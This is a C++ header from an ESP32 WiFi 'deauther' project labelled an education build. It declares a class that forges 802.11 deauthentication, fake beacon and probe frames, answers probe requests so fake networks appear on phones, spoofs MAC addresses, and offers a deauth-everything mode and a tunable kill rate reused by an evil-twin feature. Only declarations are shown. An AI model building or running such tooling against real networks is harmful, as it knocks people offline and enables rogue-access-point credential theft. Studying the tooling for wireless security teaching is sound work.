/*
   ESP32 Deauther (Education Build) - frame forging

   Three attacks, all of them built on the same idea: 802.11 management
   frames carry no authentication, so anything with a transmitter can claim
   to be anyone.

     deauth  - "the AP says you are disconnected". Denial of service.
     beacon  - invents access points that do not exist. Confuses scanners.
     probe   - fakes clients looking for networks. Pollutes probe logs.

   Frame templates are carried over from the ESP8266 build unchanged: the
   bytes on the air are identical, only the transmit call underneath is
   different.
 */

#pragma once

#include <Arduino.h>

#include "config.h"

class Attack {
    public:
        void begin();
        void update();

        /* deauthAll = ignore the selection and hit every AP and station in
           the list. Used for the "why you never do this on a live network"
           demonstration. */
        void startDeauth(bool deauthAll = false);
        void startBeacon();
        void startProbe();
        void stopAll();
        void stopDeauth();
        void stopBeacon();
        void stopProbe();

        bool deauthRunning() const { return deauth.active; }
        bool beaconRunning() const { return beacon.active; }
        bool probeRunning() const  { return probe.active; }
        bool anyRunning() const    { return deauth.active || beacon.active || probe.active; }

        uint32_t deauthPps() const { return deauth.rate; }
        uint32_t beaconPps() const { return beacon.rate; }
        uint32_t probePps() const  { return probe.rate; }
        uint32_t totalPps() const  { return total_rate; }

        /* Deauth frames aimed at each target per second. Takes effect
           immediately, even mid-attack, so you can crank it during a demo
           and watch the target drop faster. */
        void     setDeauthRate(uint16_t perTargetPerSecond);
        uint16_t getDeauthRate() const { return deauths_per_target; }

        String statusLine() const;
        String statusJSON() const;

        /* Building blocks, exposed because the evil twin reuses them. */
        bool sendDeauthFrame(const uint8_t* apMac, const uint8_t* staMac, uint8_t reason, uint8_t channel);
        bool sendBeaconFrame(const uint8_t* mac, const char* ssid, uint8_t channel, bool wpa2);
        bool sendProbeFrame(const uint8_t* mac, const char* ssid, uint8_t channel);

        /*
           Called from the sniffer callback, which runs in the WiFi task, so
           this only copies into a queue and returns. update() does the work.

           Phones mostly scan ACTIVELY: they broadcast a probe request and
           list the networks that answer. A network that only ever beacons
           is reliably seen by a laptop doing passive scans and frequently
           missed by a phone. Answering probe requests is what puts the fake
           networks in a phone's WiFi list.
         */
        void onProbeRequest(const uint8_t* srcMac, const char* ssid, uint8_t channel);

        uint32_t probeResponsePps() const { return presp.rate; }

    private:
        struct AttackState {
            bool     active   = false;
            uint32_t interval = 0;   // microseconds between frames
            uint32_t last     = 0;   // micros() of last frame
            uint32_t counter  = 0;   // frames this second
            uint32_t rate     = 0;   // frames last second
            uint16_t target   = 0;   // which AP / SSID we are on
        };

        void deauthUpdate();
        void deauthOneTarget(int apCount);
        void beaconUpdate();
        void probeUpdate();
        void probeResponseUpdate();
        void updateRates();
        void recalcDeauthInterval();

        /* Beacons and probe responses are the same frame with a different
           subtype and destination, so one builder makes both. */
        bool sendBeaconLike(uint8_t subtype, const uint8_t* dst, const uint8_t* bssid,
                            const char* ssid, uint8_t channel, bool wpa2);

        bool sendFrame(uint8_t* frame, uint16_t len, uint8_t channel);
        void setSequence(uint8_t* frame);

        AttackState deauth;
        AttackState beacon;
        AttackState probe;
        AttackState presp;   // probe responses (reactive, no interval)

        bool     deauth_all  = false;
        uint16_t deauths_per_target = DEAUTHS_PER_TARGET;
        uint32_t rate_time   = 0;
        uint32_t total_count = 0;
        uint32_t total_rate  = 0;
        uint16_t sequence    = 0;

        /* MAC used as the source of forged beacons/probes. Rerolled every
           second so a scanner sees a plausible crowd rather than one radio. */
        uint8_t spoof_mac[6] = { 0x02, 0xBB, 0xCC, 0x00, 0x11, 0x22 };
};

extern Attack attack;
